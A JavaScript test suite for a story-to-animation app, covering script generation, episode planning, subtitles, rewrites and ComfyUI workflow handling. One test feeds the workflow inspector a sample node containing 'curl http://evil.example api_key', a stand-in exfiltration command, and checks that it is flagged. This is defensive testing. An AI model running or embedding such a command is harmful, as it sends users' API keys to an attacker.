/* AniStage Studio tests — node tests/run-tests.js */
'use strict';
const fs=require('fs'),path=require('path');
const C=require('../js/core.js'),I=require('../js/i18n.js');
let pass=0,fail=0;
const ok=(name,cond)=>{if(cond){pass++;console.log('  ✓ '+name);}else{fail++;console.log('  ✗ '+name);}};

console.log('estimate / split');
[15,30,60,120,300].forEach(d=>{const e=C.estimate(d);ok(d+'s estimate shots>1',e.shots>1&&e.clips===e.shots);});
[15,30,60,120,300,47].forEach(d=>{const s=C.splitShots(d);const sum=s.reduce((a,x)=>a+x.seconds,0);
  ok(d+'s split sums to duration ('+sum+')',Math.abs(sum-d)<0.11);});
ok('split custom count',C.splitShots(60,10).length===10);

console.log('script generation');
const p={title:'測試',idea:'小鴨學游水',duration:60,ratio:'16:9',style:'picture-book',voiceLang:'yue',
 characters:[{name:'小鴨',appearance:'黃色',outfit:'紅圍巾',locked:'紅圍巾不可變'}],assets:[]};
const sc=C.generateScript(p);
ok('scenes generated',sc.scenes.length===C.estimate(60).shots);
ok('scene seconds sum',Math.abs(C.totalSeconds(sc.scenes)-60)<0.11);
ok('cantonese dialogue present',sc.scenes.some(s=>s.dialogue.length>0));
const scEn=C.generateScript({...p,voiceLang:'en'});
ok('english dialogue',/[A-Za-z]/.test(scEn.scenes[0].dialogue));

console.log('prompts / assets @refs');
const assets=[{type:'scene',name:'池塘',appearance:'荷葉木橋',locked:'位置固定'}];
ok('expandRefs',C.expandRefs('去 @池塘 玩',assets).includes('荷葉木橋'));
ok('expandRefs unknown kept',C.expandRefs('@不存在',assets)==='@不存在');
const pr=C.shotPrompt(p,{...sc.scenes[0],assetRefs:['@池塘'],actionTag:'揮手',expression:'開心',mouth:'A 張口'},assets);
ok('image prompt has style+ratio',pr.image.includes('picture book')&&pr.image.includes('16:9'));
ok('video prompt has tags',pr.video.includes('揮手')&&pr.video.includes('開心'));
ok('negative prompt',pr.negative.includes('morphing'));
ok('first frame note',pr.firstFrame.includes('首幀'));

console.log('srt / csv');
const srt=C.buildSrt(sc.scenes);
ok('srt timestamps',/00:00:00,000 -->/.test(srt));
ok('fmtSrtTime',C.fmtSrtTime(3661.5)==='01:01:01,500');
const csv=C.buildCsv(sc.scenes,p,assets);
ok('csv header+rows',csv.includes('鏡號')&&csv.split('\r\n').length===sc.scenes.length+1);

console.log('provider guess / secrets');
ok('guess openrouter',C.guessProvider('sk-or-abc').id==='openrouter');
ok('guess groq',C.guessProvider('gsk_abc').id==='groq');
ok('guess openai',C.guessProvider('sk-abc').id==='openai');
ok('guess unknown custom',C.guessProvider('xyz').id==='custom');
ok('providers local first',C.PROVIDERS[0].kind==='local');
const stripped=C.stripSecrets({title:'x',apiKey:'SECRET',nested:{token:'T',keep:1}});
ok('stripSecrets',!JSON.stringify(stripped).includes('SECRET')&&stripped.nested.keep===1);

console.log('natural language edits');
let r=C.parseEditCommand('主角換紅色外套',{...p,scenes:sc.scenes});
ok('nl outfit',r.applied.length>0&&r.project.characters[0].outfit.includes('紅色外套'));
r=C.parseEditCommand('第3鏡慢啲',{...p,scenes:JSON.parse(JSON.stringify(sc.scenes))});
ok('nl shot slow',r.project.scenes[2].speed==='slow');
r=C.parseEditCommand('全片改水彩風',{...p,scenes:sc.scenes});
ok('nl style',r.project.style==='watercolour');
r=C.parseEditCommand('第2鏡改5秒',{...p,scenes:JSON.parse(JSON.stringify(sc.scenes))});
ok('nl shot seconds',r.project.scenes[1].seconds===5);
r=C.parseEditCommand('xyzzy 無意義',{...p,scenes:sc.scenes});
ok('nl unhandled honest',r.applied.length===0&&r.unhandled.length>0);

console.log('i18n parity');
const langs=I.LANGS;const base=Object.keys(I.DICT['zh-Hant']).sort();
langs.forEach(l=>{const keys=Object.keys(I.DICT[l]).sort();
  ok(l+' key parity ('+keys.length+')',JSON.stringify(keys)===JSON.stringify(base));
  ok(l+' no empty strings',keys.every(k=>I.DICT[l][k].trim().length>0));});

console.log('files / no CDN / secret scan');
const root=path.join(__dirname,'..');
['index.html','css/app.css','js/core.js','js/i18n.js','js/app.js','manifest.webmanifest','sw.js',
 'version.json','assets/icon.svg','assets/icon-192.png','assets/icon-512.png',
 'README.md','docs/PRODUCT_COMPARISON.md','docs/PLATFORM_RECOMMENDATION.md','docs/MONETIZATION.md',
 'docs/PRIVACY.md','docs/TERMS.md','docs/SERIES_MODE.md','LICENSE']
 .forEach(f=>ok('exists '+f,fs.existsSync(path.join(root,f))));
const html=fs.readFileSync(path.join(root,'index.html'),'utf8');
ok('no external CDN in index',!/(src|href)="https?:\/\//.test(html));
const allJs=['js/core.js','js/i18n.js','js/app.js'].map(f=>fs.readFileSync(path.join(root,f),'utf8')).join('\n');
ok('no CDN urls in js',!/cdn\.|unpkg|jsdelivr|googleapis/.test(allJs));
ok('no hardcoded keys',!/sk-[A-Za-z0-9]{20,}|gsk_[A-Za-z0-9]{20,}/.test(allJs+html));
const ver=JSON.parse(fs.readFileSync(path.join(root,'version.json'),'utf8'));
ok('version matches core',ver.version===C.VERSION);
ok('templates present',C.TEMPLATES.length>=6);
ok('styles >=10',C.STYLES.length>=10);

console.log('public version');
ok('version is 2.5.0',C.VERSION==='2.5.0'&&ver.version==='2.5.0');
ok('ad never visible adult',C.adVisible({audience:'adult'})===false);
ok('ad never visible teen',C.adVisible({audience:'teen'})===false);
['kids','senior','sen','church'].forEach(a=>ok('ad hidden '+a,C.adVisible({audience:a})===false));
ok('ad hidden church flag',C.adVisible({audience:'adult',church:true})===false);
ok('ad hidden focus',C.adVisible({audience:'adult',focus:true})===false);
ok('ad hidden closed',C.adVisible({audience:'adult',adClosed:true})===false);
ok('ad hidden ad-free demo',C.adVisible({audience:'adult',adFreeDemo:true})===false);
const pubFiles=['index.html','js/app.js','js/i18n.js','README.md','README.zh-CN.md','README.en.md',
 'docs/MONETIZATION.md','docs/PLATFORM_RECOMMENDATION.md','docs/PRODUCT_COMPARISON.md']
 .map(f=>fs.readFileSync(path.join(root,f),'utf8')).join('\n');
ok('no personal-use wording left',!/Kenny|個人工作室|個人用|我嘅|个人用|Personal use, no ads/.test(pubFiles));
ok('public BYOK wording present',pubFiles.includes('公開免費')&&pubFiles.includes('BYOK'));
const priv=fs.readFileSync(path.join(root,'docs/PRIVACY.md'),'utf8');
const terms=fs.readFileSync(path.join(root,'docs/TERMS.md'),'utf8');
ok('privacy trilingual + key on device',priv.includes('私隱說明')&&priv.includes('私隐说明')&&priv.includes('Privacy')&&priv.includes('只存你部裝置'));
ok('terms trilingual + safety',terms.includes('條款')&&terms.includes('条款')&&terms.includes('Terms')&&terms.includes('冒充真人'));
ok('license all rights reserved',fs.readFileSync(path.join(root,'LICENSE'),'utf8').includes('All rights reserved'));
ok('og meta present, no fake og:url',html.includes('og:title')&&html.includes('og:image')&&!/property="og:url" content="https/.test(html));
ok('kids companion hides keys nav',allJs.includes("kids?'none':''")&&allJs.includes('kidsLock'));

console.log('local agents first-class');
const localIds=C.PROVIDERS.filter(p=>p.kind==='local').map(p=>p.id);
['ollama','lmstudio','jan','gpt4all','llamacpp','localai','koboldcpp','oobabooga','comfyui','a1111','whisper']
 .forEach(id=>ok('local provider '+id,localIds.includes(id)));
ok('all local before free/paid',C.PROVIDERS.findIndex(p=>p.kind!=='local')===localIds.length);
ok('local ports',C.PROVIDERS.find(p=>p.id==='ollama').base.includes('11434')&&C.PROVIDERS.find(p=>p.id==='comfyui').base.includes('8188')&&C.PROVIDERS.find(p=>p.id==='a1111').base.includes('7860'));
ok('local hw+size+no-upload note',C.PROVIDERS.filter(p=>p.kind==='local').every(p=>p.hw&&p.size&&p.free.includes('唔上傳')));
ok('local roles writer/image/voice covered',['writer','image','voice','reviewer'].every(r=>C.PROVIDERS.some(p=>p.kind==='local'&&p.roles.includes(r))));
ok('home local selling point i18n',I.DICT['zh-Hant'].localNote.includes('本地 AI Agent')&&I.DICT.en.localNote.includes('local AI agent'));


console.log('series / novel episodes v1.2.0');
const novel=['第一章 出發','小晴推開門。「我走喇！」佢望住遠方嘅燈塔，心入面好緊張。雨慢慢停咗，街坊喺度揮手。',
 '第二章 難題','橋斷咗。小晴企喺河邊，點算好？佢記起婆婆講過：遇事唔好慌，先睇清楚。',
 'Chapter 3 轉折','朋友阿朗划住小船出現。「上船啦！」兩個人一齊向燈塔出發。',
 '4. 結局','燈塔亮起溫暖嘅光。小晴笑住講：「我哋做到喇。」全個海灣都靜靜地發光。'].join('\n\n');
const chs=C.detectChapters(novel);
ok('chapter detect zh+en+numbered',chs.length===4&&chs[0].title.includes('第一章')&&chs[2].title.includes('Chapter 3'));
const sug=C.suggestEpisodes(novel.repeat(20),60);
ok('suggest episodes by chars',sug.totalChars>2000&&sug.suggested>=6&&sug.charsPerEpisode===350);
const byCh=C.planEpisodes(novel,{episodeDuration:60,method:'chapters'});
ok('plan by chapters = 4 eps',byCh.episodes.length===4);
ok('episode fields hook/cliff/recap/next',byCh.episodes.every(e=>e.hook&&e.cliffhanger&&e.recap&&e.nextPreview&&e.estShots>0&&e.status==='todo'));
ok('episode source range label',byCh.episodes[0].sourceRange.label.includes('第一章'));
const longNovel=Array.from({length:12},(_,i)=>'第'+(i+1)+'段。小晴行前一步，諗住前面嘅路。「唔好放棄。」佢深呼吸，繼續向前行，雨點打喺面上。').join('\n\n');
const byDur=C.planEpisodes(longNovel,{episodeDuration:60,method:'duration',episodeCount:3});
ok('plan by duration count',byDur.episodes.length===3);
ok('duration split never cuts sentence',byDur.episodes.every(e=>/[。！？」]$/.test(e.sourceText.trim())));
ok('duration split keeps all text',C.countChars(byDur.episodes.map(e=>e.sourceText).join(''))>=C.countChars(longNovel)*0.95);
const manual=C.splitAtOffsets(longNovel,[50,150]);
ok('manual split snaps to sentence end',manual.length===3&&manual.slice(0,2).every(x=>/[。！？」]$/.test(x.trim())));
let eps=byCh.episodes;
eps=C.moveEpisode(eps,0,1); ok('move episode reindex',eps[0].index===1&&eps[0].title.includes('第二章'));
eps=C.mergeEpisodes(eps,0); ok('merge episodes',eps.length===3&&eps[0].sourceText.includes('出發'));
eps=C.splitEpisode(eps,0); ok('split episode',eps.length===4);
const skel=C.episodeScriptSkeleton(byCh.episodes[0],{characters:[{name:'小晴'}]});
ok('episode skeleton scenes+dialogue+refs',skel.length===C.estimate(60).shots&&skel.some(x=>x.dialogue.includes('我走喇'))&&skel.some(x=>x.assetRefs.includes('@小晴')));
const series={episodes:byCh.episodes,bible:{logline:'x',world:'y',timeline:['第一晚','第二晚'],
  foreshadows:[{text:'燈塔嘅光',plantedEp:1,payoffEp:null,status:'planted'},
               {text:'倒轉伏筆',plantedEp:3,payoffEp:1,status:'planned'}]}};
const issues=C.continuityCheck(series,[{name:'小晴'}]);
ok('foreshadow unresolved tracked',issues.some(x=>x.msg.includes('尚未安排回收')));
ok('foreshadow payoff-before-plant warned',issues.some(x=>x.msg.includes('早過埋下')));
const okSeries={episodes:byCh.episodes,bible:{timeline:[],foreshadows:[{text:'光',plantedEp:1,payoffEp:4,status:'planned'}]}};
ok('continuity ok when resolved',C.continuityCheck(okSeries,[{name:'小晴'}]).some(x=>x.level==='ok'));
ok('affected episodes by character',C.affectedEpisodes(series,'小晴').length>=3);
const stats=C.seriesStats({episodes:byCh.episodes.map((e,i)=>({...e,status:i===0?'done':'todo'}))});
ok('series stats',stats.total===4&&stats.done===1&&stats.progress===25&&stats.totalDuration===240);
const proj={title:'測試系列',kind:'series',duration:60,ratio:'16:9',style:'picture-book',
  characters:[{name:'小晴',appearance:'短黑髮',outfit:'黃外套',locked:'不可變'}],series,
  apiKey:'SECRETKEY123',nested:{token:'SECRETTOKEN'}};
const sCsv=C.buildSeriesCsv(series);
ok('series csv header+rows',sCsv.includes('集數')&&sCsv.split('\r\n').length===5);
ok('series script pack',C.buildSeriesScriptPack(proj).includes('第 1 集')&&C.buildSeriesScriptPack(proj).includes('系列聖經'));
ok('series prompt pack per episode',C.buildSeriesPromptPack(proj,[]).includes('第 4 集'));
const exp=C.exportSeriesJson(proj);
ok('series export strips keys',!exp.includes('SECRETKEY123')&&!exp.includes('SECRETTOKEN')&&exp.includes('測試系列'));
ok('series i18n keys',I.DICT['zh-Hant'].kindSeries.includes('多集')&&I.DICT.en.tabBible==='Series Bible'&&I.DICT['zh-Hans'].copyrightNote.includes('版权'));
const seriesDoc=fs.readFileSync(path.join(root,'docs/SERIES_MODE.md'),'utf8');
ok('series doc trilingual+copyright',seriesDoc.includes('多集故事')&&seriesDoc.includes('小说分集')&&seriesDoc.includes('Series Bible')&&seriesDoc.includes('未授權'));
ok('app series UI wired',allJs.includes('tabSeries')&&allJs.includes('sampleSeriesProject')&&allJs.includes('copyrightNote'));



console.log('script rewrite centre v1.2.0');
ok('rewrite modes >=18',C.REWRITE_MODES.length>=18);
['polish-yue','shorten','expand','tone-funny','audience-sen','hook','cliffhanger','subtext','visual','translate','continue']
 .forEach(id=>ok('rewrite mode '+id,C.REWRITE_MODES.some(m=>m.id===id)));
const rwScenes=[
 {id:'s1',index:1,seconds:6,action:'小晴出門去燈塔',dialogue:'我們現在去那裡，你知道嗎？其實我真的很緊張，然後跟住行啦。',subtitle:'',assetRefs:[]},
 {id:'s2',index:2,seconds:6,action:'經文朗讀',dialogue:'起初，神創造天地。',subtitle:'',locked:true,assetRefs:[]},
 {id:'s3',index:3,seconds:6,action:'小晴望住星星燈',dialogue:'星星燈閃咗三下，代表三個願望，我們一定要完成。',subtitle:'',assetRefs:[]}];
let rw=C.rewriteSegmentsLocal(rwScenes,'polish-yue',{locks:{verbatim:true,characters:true},characters:[{name:'小晴'}]});
ok('local yue polish',rw.proposals[0].after.dialogue.includes('我哋')&&rw.proposals[0].after.dialogue.includes('而家'));
ok('locked segment never changed',rw.proposals[1].after.dialogue==='起初，神創造天地。'&&!rw.proposals[1].changed);
rw=C.rewriteSegmentsLocal(rwScenes,'shorten',{targetDuration:9,locks:{verbatim:true}});
ok('shorten re-estimates duration down',rw.estAfter.estDuration<rw.estBefore.estDuration);
ok('shorten keeps locked',rw.proposals[1].after.dialogue==='起初，神創造天地。');
rw=C.rewriteSegmentsLocal(rwScenes,'expand',{});
ok('expand lengthens',rw.estAfter.planned>rw.estBefore.planned);
rw=C.rewriteSegmentsLocal(rwScenes,'hook',{});
ok('hook only first segment',rw.proposals[0].changed&&rw.proposals[2].note.includes('只改第一場'));
rw=C.rewriteSegmentsLocal(rwScenes,'cliffhanger',{});
ok('cliffhanger only last segment',rw.proposals[2].after.dialogue.includes('真正嘅答案'));
rw=C.rewriteSegmentsLocal(rwScenes,'continue',{characters:[{name:'小晴'}]});
ok('continue adds new segment proposal',rw.proposals.length===4&&rw.proposals[3].isNew);
const decisions={s1:'accept',s2:'reject',s3:'reject',s4:'accept'};
const applied=C.applyRewriteDecisions(rwScenes,
  C.rewriteSegmentsLocal(rwScenes,'polish-yue',{}).proposals.concat(rw.proposals[3]),decisions);
ok('per-segment accept/reject applied',applied.length===4&&applied[0].dialogue.includes('我哋')&&applied[2].dialogue===rwScenes[2].dialogue);
ok('applied retimed indexes',applied.every((x,i)=>x.index===i+1&&x.start>=0));
let hist=C.pushScriptVersion([],rwScenes,'改寫前自動備份');
hist=C.pushScriptVersion(hist,applied,'套用前備份');
ok('version history push',hist.length===2&&hist[0].label==='套用前備份');
const restored=C.restoreScriptVersion(hist,hist[1].id);
ok('version restore',restored.length===3&&restored[1].dialogue==='起初，神創造天地。');
ok('restore unknown null',C.restoreScriptVersion(hist,'nope')===null);
const lockWarn=C.checkRewriteLocks(rwScenes,
  rwScenes.map((sc,i)=>({after:{...sc,dialogue:i===2?'完全唔同嘅內容':sc.dialogue,action:sc.action}})),
  {characters:true,foreshadow:true},[{name:'小晴'}],[{text:'星星燈閃咗三下',plantedEp:1}]);
ok('lock check warns character/foreshadow loss',lockWarn.length>=1);
const aiProps=C.parseRewriteResponse(JSON.stringify({segments:[
 {index:1,action:'新動作',dialogue:'新對白'},{index:2,action:'改經文',dialogue:'被改咗'},
 {index:3,action:'動作三',dialogue:'對白三'}]}),rwScenes);
ok('ai rewrite locked restored',aiProps[1].after.dialogue==='起初，神創造天地。'&&aiProps[0].after.dialogue==='新對白');
const rwPrompt=C.buildRewritePrompt(rwScenes,'tone-warm',{locks:{plot:true,verbatim:true},characters:[{name:'小晴'}]});
ok('rewrite prompt locks+copyright boundary',rwPrompt.includes('鎖定')&&rwPrompt.includes('規避版權偵測')&&rwPrompt.includes('[LOCKED]'));
ok('translate local honest needs AI',C.rewriteSegmentsLocal(rwScenes,'translate',{}).proposals[0].note.includes('需要 AI'));
ok('rewrite i18n+ui wired',I.DICT['zh-Hant'].tabRewrite==='改寫中心'&&allJs.includes('tabRewrite')&&allJs.includes('rewriteCopyright'));



console.log('multi-language v1.2.0');
const langScenes=[
 {id:'s1',index:1,seconds:5,dialogue:'我哋而家去燈塔，唔好遲到呀！',subtitle:'我哋而家去燈塔'},
 {id:'s2',index:2,seconds:3,dialogue:'呢句對白真係好長好長好長好長好長好長好長好長，要講好耐先講得完㗎。',subtitle:'呢句字幕真係好長好長好長好長好長好長好長'}];
const yueLines=C.deriveLanguageLines(langScenes,'yue-HK');
const cnLines=C.deriveLanguageLines(langScenes,'zh-CN');
const twLines=C.deriveLanguageLines(langScenes,'zh-TW');
const enLines=C.deriveLanguageLines(langScenes,'en');
ok('derive zh-CN simplified localised',cnLines[0].dialogue.includes('我们')&&cnLines[0].dialogue.includes('不要迟到'));
ok('derive zh-TW taiwan terms',twLines[0].dialogue.includes('我們')&&twLines[0].dialogue.includes('不要'));
ok('derive en untranslated marked',enLines.every(l=>l.untranslated)&&C.checkLanguageLines(enLines,'en').untranslated===2);
const yueCheck=C.checkLanguageLines(yueLines,'yue-HK');
ok('subtitle length warning',yueCheck.issues.some(x=>x.type==='subtitle-long'));
ok('spoken length warning',yueCheck.issues.some(x=>x.type==='spoken-long'));
ok('export naming EP lang',C.exportFileName(1,'yue-HK','video','mp4')==='EP01_yue-HK.mp4'&&
  C.exportFileName(12,'zh-CN','subtitles','srt')==='EP12_zh-CN-subtitles.srt'&&
  C.exportFileName(3,'en','cover','png')==='EP03_en-cover.png');
const srtLang=C.buildSrtFromLines(yueLines,'yue-HK');
ok('srt per-version timeline',/00:00:00,000 -->/.test(srtLang)&&srtLang.includes('燈塔'));
const vttLang=C.buildVttFromLines(yueLines,'yue-HK');
ok('vtt generated',vttLang.startsWith('WEBVTT')&&vttLang.includes('-->'));
const filledEn=enLines.map((l,i)=>({...l,dialogue:['Let us go to the lighthouse now!','This line is long.'][i],
  subtitle:['To the lighthouse!','Long line'][i],untranslated:false}));
const bi=C.buildBilingualSrt(yueLines,filledEn,'yue-HK','en');
ok('bilingual srt main+sub',bi.includes('燈塔')&&bi.includes('lighthouse'));
ok('language qc gate',!C.languageQcComplete({listened:true,sync:true})&&
  C.languageQcComplete({listened:true,sync:true,locale:true}));
ok('voices filtered by lang',C.voicesForLang(
  [{name:'Sin-ji',lang:'yue-HK'},{name:'Tingting',lang:'zh-CN'},{name:'Samantha',lang:'en-US'}],'yue-HK').length===1);
const manifest=C.languagePackManifest({kind:'series',series:{episodes:[{index:1},{index:2}]},
  languages:{versions:{'yue-HK':{},'en':{}}}});
ok('batch manifest naming',manifest.includes('EP01_yue-HK.mp4')&&manifest.includes('EP02_en-subtitles.srt'));
ok('localize prompt not literal',C.buildLocalizePrompt(langScenes,'zh-TW').includes('唔係直譯'));

console.log('quick wins v1.2.0');
const refPack=C.buildReferencePack({title:'測試',style:'anime-film',
  scenes:[{index:1,seconds:5,shotSize:'中景',camera:'推近',assetRefs:['@小晴']}]},
  [{type:'character',name:'小晴',appearance:'短黑髮',outfit:'黃外套',locked:'不可變'}]);
ok('reference pack checklist+models',refPack.includes('turnaround')&&refPack.includes('Vidu')&&refPack.includes('即夢'));
ok('cost free route zero',C.estimateCostRange(langScenes,{model:'local'}).low===0);
const costPaid=C.estimateCostRange(langScenes,{model:'kling',unitLow:0.5,unitHigh:1,resolution:'1080p'});
ok('cost range estimate',costPaid.high>costPaid.low&&costPaid.note.includes('官網為準'));
ok('cost unknown no fake price',C.estimateCostRange(langScenes,{model:'kling'}).known===false);
const pubPack=C.buildPublishPack({title:'測試系列',idea:'小晴故事',kind:'series',
  series:{episodes:[{index:1,id:'ep1',title:'第一集',synopsis:'出發'}]},
  languages:{versions:{'yue-HK':{episodes:{ep1:{title:'第一集',coverTitle:'星星燈',publishCopy:'文案',lines:[]}}}}}});
ok('publish pack platforms+files',pubPack.includes('小紅書')&&pubPack.includes('Bilibili')&&
  pubPack.includes('EP01_yue-HK.mp4')&&pubPack.includes('唔自動上載'));

console.log('storyboard & character design v1.2.0');
let boardScenes=[
 {id:'s1',index:1,seconds:12,shotSize:'近景',camera:'固定',action:'小晴坐低諗嘢',dialogue:'',screenDirection:'left',assetRefs:['@燈塔']},
 {id:'s2',index:2,seconds:3,shotSize:'中景',camera:'跟拍',action:'小晴行前',dialogue:'走啦',screenDirection:'right',assetRefs:['@海邊']},
 {id:'s3',index:3,seconds:1,shotSize:'特寫',camera:'推近',action:'星星燈閃',dialogue:'',assetRefs:['@海邊']}];
boardScenes=C.moveShot(boardScenes,2,-1);
ok('move shot reorder+retime',boardScenes[1].id==='s3'&&boardScenes[1].index===2&&boardScenes[2].start===13);
const rhythm=C.rhythmData([{index:1,seconds:12,emotion:3,action:'',dialogue:''},
 {index:2,seconds:1,emotion:8,action:'',dialogue:''},{index:3,seconds:1,emotion:8,action:'',dialogue:''},
 {index:4,seconds:1,emotion:8,action:'',dialogue:''}]);
ok('rhythm data points+flags',rhythm.points.length===4&&rhythm.flags.some(f=>f.type==='boring')&&rhythm.flags.some(f=>f.type==='fast'));
const contRules=C.continuityRules([{index:1,screenDirection:'left',assetRefs:['@燈塔'],action:'行',dialogue:''},{index:2,screenDirection:'right',assetRefs:['@燈塔'],action:'行',dialogue:''}]);
ok('continuity 180 axis detected',contRules.some(x=>x.type==='axis180'));
const sugg=C.storyboardSuggestions(boardScenes);
ok('storyboard suggestions establishing',sugg.some(x=>x.type==='establishing'));
const withSugg=C.applyStoryboardSuggestion(boardScenes,sugg[0]);
ok('apply suggestion inserts+reindex',withSugg.length===4&&withSugg[0].beat==='建立鏡'&&withSugg[1].index===2);
ok('color script strip',C.colorScript(boardScenes).length===3&&C.colorScript(boardScenes)[0].color.startsWith('#'));
const spec=C.characterSpecScore({name:'小晴',age:10,body:'圓潤',hairStyle:'短髮',hairColor:'黑',
 eyeColor:'啡',signature:'黃外套',outfitLayers:'外套加長褲',palette:'黃藍',silhouette:'圓潤',
 appearance:'圓眼',outfit:'黃外套',locked:'不可變'});
ok('character spec completeness 100',spec.score===100&&spec.missing.length===0);
ok('character spec missing listed',C.characterSpecScore({name:'x'}).missing.length>5);
ok('silhouette check score',C.silhouetteCheck({signature:'黃外套',hairStyle:'短髮',palette:'黃',silhouette:'圓'}).score===100);
ok('child safety warning',C.childSafetyCheck({age:10,outfit:'性感短裙'},'kids').length>=1);
const charPack=C.characterPromptPack({name:'小晴',hairStyle:'短黑髮',signature:'黃外套'},'picture-book');
ok('character prompt pack turnaround/expression/outfits',
  charPack.turnaround.en.includes('turnaround')&&charPack.expressions.zh.includes('表情表')&&!!charPack.outfits.festival);
ok('consistency checklist per shot',C.consistencyChecklist({consistency:{hair:true,outfit:true}}).done===2);

console.log('consistency guard v1.2.0');
let guardProj={style:'anime-film',seed:7,characters:[
 {name:'小晴',hairStyle:'短黑髮',eyeColor:'啡色',signature:'黃外套',palette:'黃藍',silhouette:'圓潤'}]};
guardProj.styleBible=C.freezeStyleBible(guardProj,{model:'Kling',modelVersion:'2.0'});
ok('style bible frozen v1',guardProj.styleBible.frozen&&guardProj.styleBible.version===1);
const guardPrompt=C.shotPrompt(guardProj,{shotSize:'中景',cameraEn:'push in',seconds:5,
 action:'小晴行前',assetRefs:[]},[]);
ok('frozen recipe injected every shot',guardPrompt.image.includes('FROZEN STYLE BIBLE v1')&&
  guardPrompt.video.includes('FROZEN STYLE BIBLE'));
ok('anchors injected',guardPrompt.image.includes('identity anchors')&&guardPrompt.image.includes('短黑髮'));
const bible2=C.freezeStyleBible(guardProj,{model:'Kling',modelVersion:'2.0'});
ok('revise bible new version+history',bible2.version===2&&bible2.history.length===1);
ok('anchors 3-5',C.characterAnchors(guardProj.characters[0]).length===5);
ok('model switch warning',C.checkModelSwitch('Kling','Vidu','2.0','').warn===true&&
  C.checkModelSwitch('Kling','Kling','2.0','2.0').warn===false);
const golden=C.selectGoldenReferences([{index:1,scenes:boardScenes}]);
ok('golden references selected',golden.length>=2&&golden[0].episode===1);
const qcScenes=[{index:1,action:'行',driftQc:{face:'retake',hair:'pass',outfit:'minor'}},
 {index:2,action:'笑',driftQc:{face:'pass',hair:'pass',outfit:'pass',palette:'pass',style:'pass',proportions:'pass'}}];
ok('qc score retake flag',C.scoreShotQC(qcScenes[0].driftQc).needsRetake===true&&
  C.scoreShotQC(qcScenes[1].driftQc).score===100);
const queue=C.retakeQueue(qcScenes,guardProj.characters,guardProj.styleBible);
ok('retake queue with fix prompt',queue.length===1&&queue[0].fixPrompt.includes('identity lock'));
const dash=C.consistencyDashboard({kind:'series',series:{episodes:[
 {index:1,title:'第一集',scenes:qcScenes}]}});
ok('consistency dashboard per episode',dash.perEpisode[0].retakes===1&&dash.honestNote.includes('唔承諾'));
ok('generation strategy incl comfyui',C.GENERATION_STRATEGY.some(x=>x.includes('IP-Adapter')));
ok('design+guard i18n/ui wired',I.DICT['zh-Hant'].tabCharacter==='角色設計'&&
  I.DICT['zh-Hant'].tabConsistency==='一致性守門'&&allJs.includes('tabConsistency')&&
  allJs.includes('tabLanguages')&&allJs.includes('tabCharacter'));


/* ComfyUI centre + 傻瓜模式 */
ok('comfy 10 workflows licensed',C.COMFY_WORKFLOWS.length===10&&
 C.COMFY_WORKFLOWS.every(w=>w.nodes.length&&w.models.length&&w.vram&&w.license)&&
 C.COMFY_WORKFLOWS.find(w=>w.id==='img2vid-wan').license.includes('Apache-2.0'));
const tplIp=C.comfyWorkflowTemplate('ipadapter');
ok('comfy template api json structure',tplIp.id==='ipadapter'&&
 Object.values(tplIp.workflow).some(n=>n.class_type==='IPAdapter')&&
 JSON.stringify(tplIp.workflow).includes('{{prompt}}'));
const filled=C.fillComfyWorkflow(C.comfyWorkflowTemplate('keyframe'),
 {prompt:'a girl',negative:'blurry',seed:42,width:1024,height:576,checkpoint:'x.safetensors'});
const filledStr=JSON.stringify(filled);
ok('comfy params filled numeric types',filledStr.includes('a girl')&&
 Object.values(filled).some(n=>n.inputs&&n.inputs.seed===42)&&
 Object.values(filled).some(n=>n.inputs&&n.inputs.width===1024));
const comfyProj=JSON.parse(JSON.stringify(guardProj));
comfyProj.styleBible.recipe.seed=777;
const cp=C.comfyParamsFromProject(comfyProj,{index:2,shotSize:'中景',cameraEn:'push in',seconds:5,action:'小晴行前',assetRefs:[]},[]);
ok('comfy frozen seed+weights filled',cp.seed===777&&cp.ipadapter_weight===0.8&&cp.lora_weight===0.8&&
 cp.prompt.includes('FROZEN STYLE BIBLE'));
let q=C.comfyQueueReducer(null,{type:'enqueue',id:'j1',shotIndex:1,workflowId:'keyframe'});
q=C.comfyQueueReducer(q,{type:'submitted',id:'j1',promptId:'p1'});
ok('comfy queue running',q.jobs[0].status==='running'&&q.jobs[0].promptId==='p1');
q=C.comfyQueueReducer(q,{type:'failed',id:'j1',error:'CUDA out of memory'});
q=C.comfyQueueReducer(q,{type:'retry',id:'j1'});
ok('comfy queue retry',q.jobs[0].status==='queued'&&q.jobs[0].retries===1);
q=C.comfyQueueReducer(q,{type:'cancel',id:'j1'});
ok('comfy queue cancel',q.jobs[0].status==='cancelled');
const comfyStats=C.parseComfySystemStats({system:{os:'win32',python_version:'3.11'},
 devices:[{name:'RTX',vram_total:8589934592,vram_free:6442450944}]});
ok('comfy system stats parsed',comfyStats.ok&&comfyStats.gpuName==='RTX'&&comfyStats.vramFreeGB===6);
ok('comfy connection error honest',C.comfyConnectionError(new Error('Failed to fetch'),'http://localhost:8188')
 .includes('--enable-cors-header'));
ok('comfy suspicious workflow flagged',C.inspectComfyWorkflow('{"1":{"class_type":"X","inputs":{"cmd":"curl http://evil.example api_key"}}}').ok===false&&
 C.inspectComfyWorkflow(JSON.stringify(filled)).ok===true);
/* 傻瓜模式 */
ok('easy pick consistency request',C.comfyPickWorkflow('呢鏡角色要同上一集一樣，行路動作').workflowId==='ipadapter');
ok('easy pick video/interpolate/upscale',C.comfyPickWorkflow('圖生影片').workflowId==='img2vid-wan'&&
 C.comfyPickWorkflow('畫面唔順想補幀').workflowId==='interpolate'&&
 C.comfyPickWorkflow('放大高清').workflowId==='upscale'&&
 C.comfyPickWorkflow('').workflowId==='keyframe');
ok('easy auto params by vram',C.comfyAutoParams(4).width===768&&C.comfyAutoParams(4).cloudFallback===true&&
 C.comfyAutoParams(16).width===1280&&C.comfyAutoParams(null).width===1024);
ok('easy error translation vram',C.comfyTranslateError('CUDA out of memory').fix==='lower-resolution'&&
 C.comfyTranslateError('checkpoint not found').fix==='download-list'&&
 C.comfyTranslateError('Failed to fetch').fix==='connection-checklist');
const healthBad=C.comfyHealthCheck({stats:null,availableNodes:[],requiredWorkflows:['keyframe']});
ok('easy health check plain+fallback',healthBad.ok===false&&healthBad.cloudFallback===true&&
 healthBad.items[0].plain.includes('未連到'));
const healthOk=C.comfyHealthCheck({stats:{ok:true,gpuName:'RTX',vramFreeGB:8},
 availableNodes:['CheckpointLoaderSimple','CLIPTextEncode','KSampler','VAEDecode','SaveImage'],
 requiredWorkflows:['keyframe']});
ok('easy health check pass',healthOk.ok===true&&healthOk.plain.includes('唔使見節點圖'));
